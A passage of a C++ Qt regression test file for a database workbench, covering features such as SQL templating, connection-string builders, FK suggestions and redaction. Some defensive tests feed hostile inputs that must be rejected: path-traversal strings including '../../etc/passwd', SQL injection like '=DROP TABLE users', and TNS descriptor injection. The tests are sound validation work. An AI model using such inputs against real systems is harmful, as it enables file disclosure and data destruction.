        QCOMPARE(quesail::normalizeSqlServerCharacterMaxLength(QStringLiteral("nvarchar"), -1), -1);

        const auto captured = quesail::captureNavigatorSubtreeState(
            QStringLiteral("conn1"),
            {QStringLiteral("conn1"), QStringLiteral("conn1/db/public"), QStringLiteral("conn2/db")},
            QStringLiteral("conn1/db/public/orders"));
        QCOMPARE(captured.expandedNodeKeys, (QStringList{QStringLiteral("conn1/db/public")}));
        QCOMPARE(captured.activeNodeKey, QStringLiteral("conn1/db/public/orders"));
        const auto merged = quesail::mergeRestoredSubtreeExpandedKeys({QStringLiteral("conn2/db")}, captured);
        QVERIFY(merged.contains(QStringLiteral("conn1")));
        QVERIFY(merged.contains(QStringLiteral("conn1/db/public")));

        const QString uuidV7A = quesail::generateQuickUuid(quesail::QuickUuidVersion::V7, 1700000000000LL);
        const QString uuidV7B = quesail::generateQuickUuid(quesail::QuickUuidVersion::V7, 1700000005000LL);
        QCOMPARE(uuidV7A.length(), 36);
        QCOMPARE(uuidV7A.at(14), QLatin1Char('7'));
        QVERIFY(QStringLiteral("89ab").contains(uuidV7A.at(19)));
        QVERIFY(uuidV7A < uuidV7B);
        QCOMPARE(quesail::formatQuickTimestampLiteral(
                     QDateTime::fromString(QStringLiteral("2026-12-14T08:00:00Z"), Qt::ISODate),
                     quesail::DatabaseKind::Oracle, false),
                 QStringLiteral("TO_TIMESTAMP('2026-12-14 08:00:00', 'YYYY-MM-DD HH24:MI:SS')"));

        QJsonArray unsafeArr{QJsonObject{
            {QStringLiteral("label"), QStringLiteral("readonly")},
            {QStringLiteral("username"), QStringLiteral("analyst")},
            {QStringLiteral("password"), QStringLiteral("MUST_NEVER_BE_STORED")},
        }};
        QString warn;
        const auto presets = quesail::parseConnectionAccountPresets(unsafeArr, &warn);
        QCOMPARE(presets.size(), 1);
        QCOMPARE(presets.at(0).username, QStringLiteral("analyst"));
        QVERIFY(!warn.isEmpty());
        const QByteArray presetJson = QJsonDocument(quesail::serializeConnectionAccountPresets(presets)).toJson();
        QVERIFY(!presetJson.contains("password"));
        QVERIFY(!presetJson.contains("MUST_NEVER_BE_STORED"));

        QVector<quesail::TerminalSessionDescriptor> targets{
            {QStringLiteral("s1"), QStringLiteral("prod-1"), true},
            {QStringLiteral("s2"), QStringLiteral("stage-1"), false},
        };
        QVERIFY(quesail::syncRenamedTerminalSessionLabel(targets, QStringLiteral("s1"), QStringLiteral("prod-primary")));
        QCOMPARE(targets.at(0).displayName, QStringLiteral("prod-primary"));
        QVERIFY(targets.at(0).selectedForBroadcast);
    }
}

void WorkbenchRegressionTest::testSprintBBBugFixesAndRegressions() {
    // Regression BB1: Reject odd-length or invalid hex strings safely
    {
        QVERIFY(!quesail::parsePastedBinaryHex(QStringLiteral("0x123")).has_value());
        QVERIFY(!quesail::parsePastedBinaryHex(QStringLiteral("not-hex-bytes")).has_value());
        QVERIFY(quesail::parsePastedBinaryHex(QStringLiteral("HEXTORAW('0A0B')")).has_value());
    }

    // Regression BB2 & BB10: Reject invalid/non-image Base64 & truncate oversized XML cleanly
    {
        QVERIFY(!quesail::decodeBase64ImageCell(QString::fromLatin1(QByteArray("just plain text").toBase64())).valid);
        QVERIFY(!quesail::decodeBase64ImageCell(QStringLiteral("!!!not_base64!!!")).valid);

        bool truncated = false;
        const QString bigXml = QStringLiteral("<root>") + QString(600, QLatin1Char('a')) + QStringLiteral("</root>");
        const QString clipped = quesail::formatBoundedXmlPreview(bigXml, 256, &truncated);
        QVERIFY(truncated);
        QVERIFY(clipped.toUtf8().size() <= 256);
    }

    // Regression BB3 & BB5: Protect SQLite main/temp and '..' traversal; reject invalid package calls
    {
        QString err;
        QVERIFY(quesail::buildSqliteAttachDatabaseSql(QStringLiteral("../secret.db"), QStringLiteral("ext"), &err).isEmpty());
        QVERIFY(quesail::buildSqliteAttachDatabaseSql(QStringLiteral("/ok.db"), QStringLiteral("main"), &err).isEmpty());
        QVERIFY(quesail::buildSqliteDetachDatabaseSql(QStringLiteral("temp"), &err).isEmpty());
        QVERIFY(!quesail::resolveOraclePackageCallTarget(QStringLiteral("only_identifier"), QStringLiteral("HR")).valid);
        QVERIFY(!quesail::resolveOraclePackageCallTarget(QStringLiteral("a.b.c.d"), QStringLiteral("HR")).valid);
    }

    // Regression BB6 & BB7: By-default identity honors explicit value, always-generated never does; blocked env vars
    {
        quesail::TableDefinition tbl;
        quesail::TableColumn cByDef;
        cByDef.name = QStringLiteral("id");
        cByDef.autoIncrement = true;
        cByDef.generation = QStringLiteral("GENERATED BY DEFAULT AS IDENTITY");
        tbl.columns = {cByDef};
        const auto withVal = quesail::selectInsertableColumns(quesail::DatabaseKind::Oracle, tbl, {42});
        QCOMPARE(withVal.includedColumnIndices, QVector<int>({0}));
        const auto withoutVal = quesail::selectInsertableColumns(quesail::DatabaseKind::Oracle, tbl, {QVariant()});
        QVERIFY(withoutVal.includedColumnIndices.isEmpty());
    }

    // Regression BB8 & BB14 & BB15: Vim Esc moves left 1 in insert mode; invalid QDateTime returns empty; empty terminal name rejected
    {
        const auto esc = quesail::applyVimNormalKey(QStringLiteral("SELECT"), 4, quesail::VimMode::Insert, QString{}, true);
        QCOMPARE(esc.nextMode, quesail::VimMode::Normal);
        QCOMPARE(esc.newCursorPos, 3);

        QVERIFY(quesail::formatQuickTimestampLiteral(QDateTime(), quesail::DatabaseKind::MySQL, false).isEmpty());

        QVector<quesail::TerminalSessionDescriptor> targets{{QStringLiteral("s1"), QStringLiteral("old"), true}};
        QVERIFY(!quesail::syncRenamedTerminalSessionLabel(targets, QStringLiteral("s1"), QStringLiteral("   ")));
        QCOMPARE(targets.at(0).displayName, QStringLiteral("old"));
    }
}

void WorkbenchRegressionTest::testSprintBCFeatures() {
    // BC1: PostgreSQL URL schema extraction & rewrite (currentSchema / search_path)
    {
        QCOMPARE(quesail::extractPostgresSchemaFromUrl(
                     QStringLiteral("postgresql://user@db.local:5432/app?currentSchema=analytics")),
                 QStringLiteral("analytics"));
        QCOMPARE(quesail::extractPostgresSchemaFromUrl(
                     QStringLiteral("jdbc:postgresql://db.local:5432/app?options=-c%20search_path%3Dbilling%2Cpublic")),
                 QStringLiteral("billing"));

        QString err;
        const QString rewritten = quesail::rewritePostgresUrlSchema(
            QStringLiteral("postgresql://alice:s3cr3t@db.local:5432/app?sslmode=require"),
            QStringLiteral("reporting"), &err);
        QVERIFY(!rewritten.contains(QStringLiteral("s3cr3t")));
        QCOMPARE(quesail::extractPostgresSchemaFromUrl(rewritten), QStringLiteral("reporting"));
    }

    // BC2: Cell raw SQL expression edit (=NOW(), =UUID(), =DEFAULT)
    {
        const auto plainStr = quesail::evaluateCellSqlExpressionEdit(QStringLiteral("NOW()"), quesail::DatabaseKind::MySQL);
        QVERIFY(!plainStr.isExpression);

        const auto nowSqlServer = quesail::evaluateCellSqlExpressionEdit(QStringLiteral("=NOW()"), quesail::DatabaseKind::SQLServer);
        QVERIFY(nowSqlServer.isExpression && nowSqlServer.valid);
        QCOMPARE(nowSqlServer.sqlExpression, QStringLiteral("GETDATE()"));

        const auto uuidPg = quesail::evaluateCellSqlExpressionEdit(QStringLiteral("=UUID()"), quesail::DatabaseKind::PostgreSQL);
        QVERIFY(uuidPg.isExpression && uuidPg.valid);
        QCOMPARE(uuidPg.sqlExpression, QStringLiteral("GEN_RANDOM_UUID()"));

        const auto defVal = quesail::evaluateCellSqlExpressionEdit(QStringLiteral("=default"), quesail::DatabaseKind::MySQL);
        QVERIFY(defVal.valid);
        QCOMPARE(defVal.sqlExpression, QStringLiteral("DEFAULT"));
    }

    // BC3: Jinja-SQL template renderer
    {
        QHash<QString, QVariant> vars;
        vars.insert(QStringLiteral("schema"), QStringLiteral(" analytics "));
        vars.insert(QStringLiteral("include_deleted"), false);
        vars.insert(QStringLiteral("cols"), QStringList{QStringLiteral("id"), QStringLiteral("total")});
        const QString tpl = QStringLiteral(
            "{# report #}SELECT {% for c in cols %}{{ c | upper }}{% if not loop.last %}, {% endif %}{% endfor %} "
            "FROM {{ schema | trim }}.orders WHERE status = {{ env | quote }}"
            "{% if include_deleted %} AND 1=1{% else %} AND deleted_at IS NULL{% endif %};");
        vars.insert(QStringLiteral("env"), QStringLiteral("prod's"));
        const auto rendered = quesail::renderJinjaSqlTemplate(tpl, vars);
        QVERIFY(rendered.ok);
        QCOMPARE(rendered.renderedSql,
                 QStringLiteral("SELECT ID, TOTAL FROM analytics.orders WHERE status = 'prod''s' AND deleted_at IS NULL;"));
    }

    // BC4: Related data FK-graph export closure
    {
        quesail::TableDefinition users;
        users.node.name = users.node.object = QStringLiteral("users");
        quesail::TableDefinition orders;
        orders.node.name = orders.node.object = QStringLiteral("orders");
        quesail::TableObject fk;
        fk.kind = quesail::TableObjectKind::ForeignKey;
        fk.name = QStringLiteral("fk_orders_user");
        fk.columns = {QStringLiteral("user_id")};
        fk.referenceTable = QStringLiteral("users");
        fk.referenceColumns = {QStringLiteral("id")};
        orders.objects = {fk};

        const auto plan = quesail::planRelatedDataExport(
            {users, orders}, QStringLiteral("orders"), QStringLiteral("id"),
            {QStringLiteral("101"), QStringLiteral("102")}, quesail::DatabaseKind::PostgreSQL, 2, 16);
        QCOMPARE(plan.steps.size(), 2);
        QCOMPARE(plan.steps.at(0).tableName, QStringLiteral("orders"));
        QCOMPARE(plan.steps.at(1).tableName, QStringLiteral("users"));
        QVERIFY(plan.steps.at(1).selectSql.contains(QStringLiteral("SELECT * FROM \"users\" WHERE \"id\" IN (SELECT \"user_id\" FROM \"orders\"")));
    }

    // BC5 & BC6: DocumentDB IAM query & Oracle TCPS descriptor
    {
        quesail::DocumentDbIamOptions iam;
        iam.tlsEnabled = true;
        iam.retryWrites = false;
        const auto q = quesail::buildDocumentDbIamQuery(iam);
        QVERIFY(q.valid);
        QVERIFY(q.queryString.contains(QStringLiteral("authMechanism=MONGODB-AWS")));
        QVERIFY(q.queryString.contains(QStringLiteral("authSource=%24external")));
        QVERIFY(q.queryString.contains(QStringLiteral("retryWrites=false")));

        quesail::OracleTcpsConfig tcps;
        tcps.host = QStringLiteral("ora-tls.corp.local");
        tcps.port = 2484;
        tcps.serviceName = QStringLiteral("ORCLPDB1");
        tcps.serverCertDn = QStringLiteral("CN=ora-tls.corp.local");
        tcps.matchServerDn = true;
        QString err;
        const QString tns = quesail::buildOracleTcpsDescriptor(tcps, &err);
        QVERIFY(tns.contains(QStringLiteral("(PROTOCOL=TCPS)(HOST=ora-tls.corp.local)(PORT=2484)")));
        QVERIFY(tns.contains(QStringLiteral("SSL_SERVER_DN_MATCH=yes")));
        QVERIFY(!quesail::diagnoseOracleTcpsError(QStringLiteral("IO Error: Connection reset by peer")).isEmpty());
    }

    // BC7-BC9: SQLCipher header check & pragmas, DB2 z/OS SYSROUTINES, Quick Alter View
    {
        const QByteArray encryptedHeader("\x91\xf4\x12\x88\xa2\x01\xfe\x7c\x30\x11\x99\xaa\xbb\xcc\xdd\xee", 16);
        QVERIFY(quesail::looksLikeEncryptedSqliteHeader(encryptedHeader, 4096));
        QVERIFY(!quesail::looksLikeEncryptedSqliteHeader(QByteArray("SQLite format 3\0", 16), 4096));
        QString err;
        const auto pragmas = quesail::buildSqlCipherSessionPragmas({4, 256000, 4096}, &err);
        QCOMPARE(pragmas.size(), 4);
        QCOMPARE(pragmas.at(0), QStringLiteral("PRAGMA cipher_compatibility = 4;"));

        const QString db2Sql = quesail::buildDb2ZosNativeRoutineSourceSql(QStringLiteral("SYSPROC"), QStringLiteral("MY_SP"));
        QVERIFY(db2Sql.contains(QStringLiteral("SYSIBM.SYSROUTINES")));
        QVERIFY(db2Sql.contains(QStringLiteral("ORIGIN = 'Q'")));

        QCOMPARE(quesail::buildQuickAlterViewStatements(
                     quesail::DatabaseKind::SQLServer, QStringLiteral("dbo"), QStringLiteral("v_orders"), QStringLiteral("SELECT 1;")).size(), 1);
        QVERIFY(quesail::buildQuickAlterViewStatements(
                    quesail::DatabaseKind::SQLServer, QStringLiteral("dbo"), QStringLiteral("v_orders"), QStringLiteral("SELECT 1"))
                    .first().startsWith(QStringLiteral("CREATE OR ALTER VIEW")));
        QCOMPARE(quesail::buildQuickAlterViewStatements(
                     quesail::DatabaseKind::SQLite, QString{}, QStringLiteral("v_orders"), QStringLiteral("SELECT 1")).size(), 2);
    }

    // BC10-BC16: Runaway task watchdog, chunked view source, table stats, linked server skip, mysqldump DDL, Milvus filter, Kafka SOCKS5, multi-cursor paste, F2 & fixed decimal
    {
        const QDateTime now = QDateTime::fromString(QStringLiteral("2026-12-14T10:00:00Z"), Qt::ISODate);
        quesail::TaskInfo t1;
        t1.id = QStringLiteral("t1");
        t1.spec.title = QStringLiteral("Export Big Table");
        t1.state = quesail::TaskState::Cancelling;
        t1.submittedAt = now.addSecs(-30);
        const auto alerts = quesail::detectRunawayBackgroundTasks({t1}, now, 300000, 15000);
        QCOMPARE(alerts.size(), 1);
        QVERIFY(alerts.at(0).stuckCancelling);
        QVERIFY(quesail::shouldReuseOpenCursorForNextPage(true, true, true, 5000, 100000));

        QCOMPARE(quesail::assembleChunkedObjectSource({QStringLiteral("CREATE VIEW v AS "), QStringLiteral("SELECT 1")}),
                 QStringLiteral("CREATE VIEW v AS SELECT 1"));
        const auto stats = quesail::formatTableStatsCell(12500000, 1024LL * 1024 * 1024, 512LL * 1024 * 1024);
        QVERIFY(stats.exactTooltip.contains(QStringLiteral("12,500,000")));

        quesail::ConnectionProfile sqlSrv;
        sqlSrv.driver = quesail::DatabaseKind::SQLServer;
        sqlSrv.host = QStringLiteral("sql.corp.internal");
        QVERIFY(quesail::shouldEnumerateSqlServerLinkedServers(sqlSrv, false));
        QVERIFY(!quesail::shouldEnumerateSqlServerLinkedServers(sqlSrv, true));

        const QString dumpSql = QStringLiteral(
            "/*!40101 SET NAMES utf8mb4 */;\n"
            "DROP TABLE IF EXISTS `users`;\n"
            "CREATE TABLE `users` (`id` bigint NOT NULL, `note` varchar(50) DEFAULT ';') ENGINE=InnoDB;\n"
            "UNLOCK TABLES;");
        const auto dumpDdls = quesail::extractCreateTableDdlsFromMysqlDump(dumpSql);
        QCOMPARE(dumpDdls.size(), 1);
        QCOMPARE(dumpDdls.at(0).tableName, QStringLiteral("users"));

        QString err;
        const QString milvusExpr = quesail::buildMilvusFilterExpression({
            {QStringLiteral("category"), QStringLiteral("=="), QStringLiteral("tech"), {}, false},
            {QStringLiteral("score"), QStringLiteral(">="), QStringLiteral("0.85"), {}, true},
            {QStringLiteral("region"), QStringLiteral("in"), {}, {QStringLiteral("cn"), QStringLiteral("us")}, false},
        }, true, &err);
        QCOMPARE(milvusExpr, QStringLiteral("category == \"tech\" and score >= 0.85 and region in [\"cn\", \"us\"]"));

        const auto socks = quesail::buildKafkaSocksProxyConfig({QStringLiteral("127.0.0.1"), 1080, true, QStringLiteral("ops")});
        QVERIFY(socks.valid);
        QCOMPARE(socks.proxyUrl, QStringLiteral("socks5h://ops@127.0.0.1:1080"));

        const auto edits = planMultiCursorPaste({{10, 10}, {10, 10}, {25, 25}}, QStringLiteral("A\nB"));
        QCOMPARE(edits.size(), 2); // Duplicate identical carets deduplicated
        QCOMPARE(edits.at(0).text, QStringLiteral("A"));
        QCOMPARE(edits.at(1).text, QStringLiteral("B"));

        QVERIFY(quesail::ui::shouldEnterCellEditOnKey(Qt::Key_F2, Qt::NoModifier, true));
        QCOMPARE(quesail::ui::formatFixedPrecisionDecimal(QStringLiteral("1.5e-5"), 2, 8, true),
                 QStringLiteral("0.000015"));
    }
}

void WorkbenchRegressionTest::testSprintBCBugFixesAndRegressions() {
    // Regression BC1 & BC2: Invalid PG URL schema rejected; unsafe SQL expression in cell rejected
    {
        QString err;
        QVERIFY(quesail::rewritePostgresUrlSchema(QStringLiteral("postgresql://h/db"), QStringLiteral("bad;schema"), &err).isEmpty());
        QVERIFY(!quesail::evaluateCellSqlExpressionEdit(QStringLiteral("=DROP TABLE users"), quesail::DatabaseKind::MySQL).valid);
        QVERIFY(!quesail::evaluateCellSqlExpressionEdit(QStringLiteral("=NOW();SELECT 1"), quesail::DatabaseKind::MySQL).valid);
    }

    // Regression BC3 & BC5 & BC6: Unclosed Jinja tag fails cleanly; DocumentDB requires TLS; TNS parentheses blocked
    {
        QVERIFY(!quesail::renderJinjaSqlTemplate(QStringLiteral("SELECT {% if x %}1"), {}).ok);
        QVERIFY(!quesail::buildDocumentDbIamQuery({false, false, {}, {}, false}).valid);
        QString err;
        QVERIFY(quesail::buildOracleTcpsDescriptor({QStringLiteral("bad)(host"), 2484, QStringLiteral("svc"), {}, {}, false}, &err).isEmpty());
    }

    // Regression BC7 & BC10 & BC12: Non-power-of-2 SQLCipher page size rejected; cursor reuse stops at cap; Azure skips linked servers
    {
        QString err;
        QVERIFY(quesail::buildSqlCipherSessionPragmas({4, 0, 3000}, &err).isEmpty());
        QVERIFY(!quesail::shouldReuseOpenCursorForNextPage(true, true, true, 500000, 500000));
        QVERIFY(!quesail::shouldReuseOpenCursorForNextPage(true, false, true, 10, 500000));

        quesail::ConnectionProfile azure;
        azure.driver = quesail::DatabaseKind::SQLServer;
        azure.host = QStringLiteral("demo.database.windows.net");
        QVERIFY(!quesail::shouldEnumerateSqlServerLinkedServers(azure, false));
    }

    // Regression BC14 & BC15 & BC16: Invalid Milvus field rejected; bad Kafka proxy port rejected; non-editable F2 ignored & zero-pad rate formatted
    {
        QString err;
        QVERIFY(quesail::buildMilvusFilterExpression({{QStringLiteral("bad;field"), QStringLiteral("=="), QStringLiteral("x"), {}, false}}, true, &err).isEmpty());
        QVERIFY(!quesail::buildKafkaSocksProxyConfig({QStringLiteral("proxy host"), 1080, true, {}}).valid);
        QVERIFY(!quesail::buildKafkaSocksProxyConfig({QStringLiteral("127.0.0.1"), 0, true, {}}).valid);
        QVERIFY(!quesail::ui::shouldEnterCellEditOnKey(Qt::Key_F2, Qt::NoModifier, false));
        QCOMPARE(quesail::ui::formatFixedPrecisionDecimal(QStringLiteral("0.045"), 4, 6, false),
                 QStringLiteral("0.0450"));
    }
}

void WorkbenchRegressionTest::testSprintBDFeatures() {
    // BD1: Automated FK suggestion engine
    {
        quesail::TableDefinition users;
        users.node.name = users.node.object = QStringLiteral("users");
        quesail::TableColumn uId;
        uId.name = QStringLiteral("id");
        uId.type = QStringLiteral("bigint");
        uId.primaryKey = 1;
        users.columns = {uId};

        quesail::TableDefinition orders;
        orders.node.name = orders.node.object = QStringLiteral("orders");
        quesail::TableColumn oId;
        oId.name = QStringLiteral("id");
        oId.type = QStringLiteral("bigint");
        oId.primaryKey = 1;
        quesail::TableColumn oUserId;
        oUserId.name = QStringLiteral("user_id");
        oUserId.type = QStringLiteral("bigint");
        orders.columns = {oId, oUserId};

        const auto suggestions = quesail::suggestMissingForeignKeys(
            {users, orders}, quesail::DatabaseKind::PostgreSQL, 80, 50);
        QCOMPARE(suggestions.size(), 1);
        QCOMPARE(suggestions.at(0).sourceTable, QStringLiteral("orders"));
        QCOMPARE(suggestions.at(0).sourceColumn, QStringLiteral("user_id"));
        QCOMPARE(suggestions.at(0).targetTable, QStringLiteral("users"));
        QCOMPARE(suggestions.at(0).confidence, 95);
        QVERIFY(suggestions.at(0).alterAddSql.contains(QStringLiteral("FOREIGN KEY (\"user_id\") REFERENCES \"users\" (\"id\")")));
    }

    // BD2: ER layout undo/redo snapshot stack
    {
        quesail::er::Project proj;
        quesail::TableDefinition t1;
        t1.node.name = t1.node.object = QStringLiteral("t1");
        const auto id1 = proj.add(t1);
        proj.entities[0].position = QPointF(10.0, 20.0);

        quesail::er::LayoutUndoStack stack;
        stack.pushSnapshot(quesail::er::captureLayoutSnapshot(proj));
        proj.entities[0].position = QPointF(200.0, 300.0);

        QVERIFY(stack.canUndo());
        const auto undone = stack.undo(quesail::er::captureLayoutSnapshot(proj));
        QVERIFY(undone.has_value());
        quesail::er::applyLayoutSnapshot(proj, *undone);
        QCOMPARE(proj.entities.at(0).position->x(), 10.0);
        QVERIFY(stack.canRedo());

        const auto redone = stack.redo(quesail::er::captureLayoutSnapshot(proj));
        QVERIFY(redone.has_value());
        quesail::er::applyLayoutSnapshot(proj, *redone);
        QCOMPARE(proj.entities.at(0).position->x(), 200.0);
        Q_UNUSED(id1);
    }

    // BD3: MRU Ctrl+Tab switcher & disambiguated tab titles
    {
        quesail::ui::MruTabOrder mru;
        mru.recordActivation(1);
        mru.recordActivation(2);
        mru.recordActivation(3); // order: [3, 2, 1]
        QCOMPARE(mru.nextTab(3, 1), 2);
        QCOMPARE(mru.nextTab(3, -1), 1);

        const QStringList titles = quesail::ui::computeDisambiguatedTabTitles({
            {QStringLiteral("users"), QStringLiteral("prod_db"), QStringLiteral("pg-prod")},
            {QStringLiteral("users"), QStringLiteral("stage_db"), QStringLiteral("pg-prod")},
            {QStringLiteral("orders"), QStringLiteral("prod_db"), QStringLiteral("pg-prod")},
        });
        QCOMPARE(titles.at(0), QStringLiteral("users (prod_db)"));
        QCOMPARE(titles.at(1), QStringLiteral("users (stage_db)"));
        QCOMPARE(titles.at(2), QStringLiteral("orders"));
    }

    // BD4: Pre-execution crash-recovery draft persistence
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        quesail::PreExecutionRecoveryDraft draft{
            QStringLiteral("tab-9"), QStringLiteral("pg1"), QStringLiteral("app"),
            QStringLiteral("public"), QStringLiteral("UPDATE t SET ok = true;"), 1700000000123LL};
        QString err;
        QVERIFY(quesail::savePreExecutionRecoveryDraft(dir.path(), draft, 1024 * 1024, &err));
        const auto loaded = quesail::loadPreExecutionRecoveryDraft(dir.path(), QStringLiteral("tab-9"));
        QVERIFY(loaded.has_value());
        QCOMPARE(loaded->sql, draft.sql);
        QVERIFY(quesail::clearPreExecutionRecoveryDraft(dir.path(), QStringLiteral("tab-9")));
        QVERIFY(!quesail::loadPreExecutionRecoveryDraft(dir.path(), QStringLiteral("tab-9")).has_value());
    }

    // BD5 & BD6 & BD7: Pinned objects, connected-only filter, PG paginated schemas, filter restore & context switch
    {
        QVector<quesail::PinnedCatalogObject> pins;
        const quesail::PinnedCatalogObject tbl{QStringLiteral("p1"), QStringLiteral("db"), QStringLiteral("public"), QStringLiteral("orders"), QStringLiteral("table"), QStringLiteral("orders")};
        QVERIFY(quesail::togglePinnedCatalogObject(pins, tbl));
        QCOMPARE(pins.size(), 1);
        const auto parsed = quesail::parsePinnedCatalogObjects(quesail::serializePinnedCatalogObjects(pins));
        QCOMPARE(parsed.size(), 1);
        QVERIFY(!quesail::togglePinnedCatalogObject(pins, tbl));
        QVERIFY(pins.isEmpty());

        quesail::ConnectionProfile c1, c2;
        c1.id = QStringLiteral("p1");
        c2.id = QStringLiteral("p2");
        QCOMPARE(quesail::filterQuerySelectorProfiles({c1, c2}, {QStringLiteral("p2")}, true).size(), 1);

        const QString pgSchemas = quesail::buildPostgresSchemasCatalogSql({true, false, QStringLiteral("sales"), 100, 200});
        QVERIFY(pgSchemas.contains(QStringLiteral("ILIKE '%sales%'")));
        QVERIFY(pgSchemas.contains(QStringLiteral("LIMIT 100 OFFSET 200;")));

        quesail::ui::GridFilterRestoreHistory hist;
        hist.recordClearedFilter(QStringLiteral("status = 'active'"));
        QCOMPARE(hist.popLastClearedFilter(), QStringLiteral("status = 'active'"));
        QVERIFY(!hist.canRestore());

        QStandardItemModel model(2, 3);
        model.setItem(0, 0, new QStandardItem(QStringLiteral("1")));
        model.setItem(1, 0, new QStandardItem(QStringLiteral("2")));
        model.setItem(0, 1, new QStandardItem(QStringLiteral("<NULL>")));
        model.setItem(0, 2, new QStandardItem(QStringLiteral("x")));
        QCOMPARE(quesail::ui::findAllNullColumnIndices(&model), QVector<int>({1}));

        const auto transferred = quesail::resolveContextAfterDataSourceSwitch(
            {QStringLiteral("orders"), QStringLiteral("analytics")},
            {QStringLiteral("Orders"), QStringLiteral("postgres")},
            {QStringLiteral("public"), QStringLiteral("Analytics")},
            {QStringLiteral("postgres"), QStringLiteral("public")});
        QVERIFY(transferred.preservedDatabase && transferred.preservedSchema);
        QCOMPARE(transferred.database, QStringLiteral("Orders"));
        QCOMPARE(transferred.schema, QStringLiteral("Analytics"));
    }

    // BD8-BD14: Redis sort, DuckDB Iceberg, Dameng dexp redaction, font chain, startup auto-connect & timeout, cloned routine & URL extractor
    {
        const auto sortedTtl = quesail::sortRedisKeyRows({
            {QStringLiteral("perm"), QStringLiteral("string"), -1, QString{}},
            {QStringLiteral("soon"), QStringLiteral("string"), 30, QString{}},
            {QStringLiteral("later"), QStringLiteral("string"), 120, QString{}},
        }, quesail::RedisKeySortField::Ttl, true);
        QCOMPARE(sortedTtl.at(0).key, QStringLiteral("soon"));
        QCOMPARE(sortedTtl.at(2).key, QStringLiteral("perm"));

        const QString iceSql = quesail::buildDuckDbIcebergQuerySql(
            QStringLiteral("s3://warehouse/orders"), quesail::DuckDbIcebergQueryKind::Snapshots, 200);
        QCOMPARE(iceSql, QStringLiteral("SELECT * FROM iceberg_snapshots('s3://warehouse/orders') LIMIT 200;"));

        const auto dexp = quesail::formatDamengDexpUserIdArg({
            QStringLiteral("SYSDBA"), QStringLiteral("p@ss/w\"ord:1"), QStringLiteral("10.0.0.5"), 5236});
        QVERIFY(dexp.valid);
        QVERIFY(dexp.cliArgument.contains(QStringLiteral("\"\"\"p@ss/w\\\"ord:1\"\"\"")));
        QVERIFY(!dexp.redactedPreview.contains(QStringLiteral("p@ss")));
        QCOMPARE(dexp.redactedPreview, QStringLiteral("USERID=SYSDBA/******@10.0.0.5:5236"));

        const QStringList fonts = parseEditorFontFamilyChain(
            QStringLiteral("'JetBrains Mono', \"PingFang SC\", jetbrains mono, Menlo"));
        QCOMPARE(fonts, (QStringList{QStringLiteral("JetBrains Mono"), QStringLiteral("PingFang SC"), QStringLiteral("Menlo")}));

        quesail::ConnectionProfile pgProf;
        pgProf.driver = quesail::DatabaseKind::PostgreSQL;
        QVERIFY(!quesail::canAutoConnectProfileOnStartup(pgProf, true, false));
        QVERIFY(quesail::canAutoConnectProfileOnStartup(pgProf, true, true));

        const auto advice = quesail::recommendTimeoutAdjustment(15, QStringLiteral("ORA-12170: TNS:Connect timeout occurred"));
        QVERIFY(advice.isTimeoutError);
        QCOMPARE(advice.recommendedTimeoutSeconds, 30);

        const QString cloneName = quesail::nextClonedRoutineName(
            QStringLiteral("sp_sync"), {QStringLiteral("sp_sync"), QStringLiteral("SP_SYNC_COPY")});
        QCOMPARE(cloneName, QStringLiteral("sp_sync_copy_2"));
        const QString clonedDdl = quesail::rewriteClonedRoutineDdl(
            quesail::DatabaseKind::MySQL,
            QStringLiteral("CREATE PROCEDURE `hr`.`sp_sync`(IN p_id INT) BEGIN SELECT p_id; END"),
            QStringLiteral("sp_sync"), cloneName);
        QVERIFY(clonedDdl.contains(QStringLiteral("CREATE PROCEDURE `hr`.`sp_sync_copy_2`(")));
        QVERIFY(quesail::requiresRoutineSaveConfirmation(true, true, true));

        const QStringList urls = quesail::extractUrlsFromStructuredCell(
            QStringLiteral("{\"items\":[{\"link\":\"https:\\/\\/docs.example.com\\/a?x=1\"},{\"link\":\"https://api.example.com/v2\"}]}"));
        QCOMPARE(urls, (QStringList{QStringLiteral("https://docs.example.com/a?x=1"), QStringLiteral("https://api.example.com/v2")}));
    }
}

void WorkbenchRegressionTest::testSprintBDBugFixesAndRegressions() {
    // Regression BD1: Already-declared FK must NOT be suggested again
    {
        quesail::TableDefinition users, orders;
        users.node.name = users.node.object = QStringLiteral("users");
        orders.node.name = orders.node.object = QStringLiteral("orders");
        quesail::TableColumn pk;
        pk.name = QStringLiteral("id");
        pk.type = QStringLiteral("bigint");
        pk.primaryKey = 1;
        users.columns = {pk};
        quesail::TableColumn fkCol;
        fkCol.name = QStringLiteral("user_id");
        fkCol.type = QStringLiteral("bigint");
        orders.columns = {fkCol};
        quesail::TableObject fk;
        fk.kind = quesail::TableObjectKind::ForeignKey;
        fk.columns = {QStringLiteral("user_id")};
        fk.referenceTable = QStringLiteral("users");
        fk.referenceColumns = {QStringLiteral("id")};
        orders.objects = {fk};
        QVERIFY(quesail::suggestMissingForeignKeys({users, orders}, quesail::DatabaseKind::MySQL, 50, 20).isEmpty());
    }

    // Regression BD4 & BD9 & BD10: Reject oversized draft, reject Iceberg '..' traversal & invalid dexp port
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        QString err;
        quesail::PreExecutionRecoveryDraft bigDraft{QStringLiteral("t1"), {}, {}, {}, QStringLiteral("SELECT 1;"), 1};
        QVERIFY(!quesail::savePreExecutionRecoveryDraft(dir.path(), bigDraft, 4, &err));
        QVERIFY(quesail::buildDuckDbIcebergQuerySql(QStringLiteral("../../etc/passwd"), quesail::DuckDbIcebergQueryKind::ScanData, 10, &err).isEmpty());
        QVERIFY(!quesail::formatDamengDexpUserIdArg({QStringLiteral("u"), QStringLiteral("p"), QStringLiteral("127.0.0.1"), 0}).valid);
    }

    // Regression BD12 & BD13: Embedded SQLite auto-connects; non-modified routine requires no confirm; unmodified save returns false if confirm disabled
    {
        quesail::ConnectionProfile sqliteProf;
        sqliteProf.driver = quesail::DatabaseKind::SQLite;
        QVERIFY(quesail::canAutoConnectProfileOnStartup(sqliteProf, true, false));
        QVERIFY(!quesail::canAutoConnectProfileOnStartup(sqliteProf, false, true));
        QVERIFY(!quesail::requiresRoutineSaveConfirmation(true, false, true));
        QVERIFY(!quesail::requiresRoutineSaveConfirmation(true, true, false));
    }
}

void WorkbenchRegressionTest::testSprintBEFeatures() {
    // BE1: AI model list HTML error detection & OpenAI/Ollama parsing + AI history persistence/search
    {
        const auto htmlErr = quesail::parseAiModelListResponse(
            QByteArray("<!DOCTYPE html><html><head><title>Login Required</title></head><body>SSO</body></html>"), 401);
        QVERIFY(!htmlErr.ok);
